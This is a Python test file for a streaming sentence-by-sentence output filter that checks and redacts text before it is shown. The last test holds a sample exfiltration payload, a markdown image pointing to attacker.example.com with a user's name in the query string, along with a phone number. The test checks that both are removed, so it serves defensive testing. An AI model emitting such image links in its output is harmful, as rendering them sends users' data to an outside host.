"""Step 2: stream prose, never unchecked text (answer.SentenceGuard.feed)."""
from pravah_ship.answer import SentenceGuard, output_layer


def upper(text):
    return text.upper(), (["changed"] if text.strip() else [])


def test_whole_sentences_only_and_the_rest_waits():
    g = SentenceGuard(lambda t: (t, []))
    assert g.feed("Charging stops wh") == []
    assert g.feed("ile E-17 is shown. Dry the") == ["Charging stops while E-17 is shown."]
    assert g.buffer == " Dry the"
    assert g.feed(" port!\nThen") == [" Dry the port!", "\n"]
    assert g.flush() == ["Then"]


def test_every_sentence_goes_through_the_check_and_nothing_is_lost():
    g = SentenceGuard(upper)
    text = "दो साल। Two years? Yes. 3.5 kW stays together"
    pieces = []
    for ch in text:                                   # one character at a time, as a slow stream would arrive
        pieces += g.feed(ch)
    pieces += g.flush()
    assert "".join(pieces) == text.upper()
    assert pieces[0] == "दो साल।" and "3.5 KW STAYS TOGETHER" in pieces[-1]
    assert len(g.findings) == len(pieces)


def test_lab_11s_output_layer_removes_an_image_before_anyone_sees_it():
    g = SentenceGuard(output_layer(allowed=set()))
    streamed = g.feed("See ![x](https://attacker.example.com/p.png?d=kavya) now. Call +91 98765 40002.")
    streamed += g.flush()
    shown = "".join(streamed)
    assert "attacker" not in shown and "[image removed]" in shown
    assert "98765 40002" not in shown and "[withheld]" in shown
    assert set(g.findings) == {"image", "phone"}
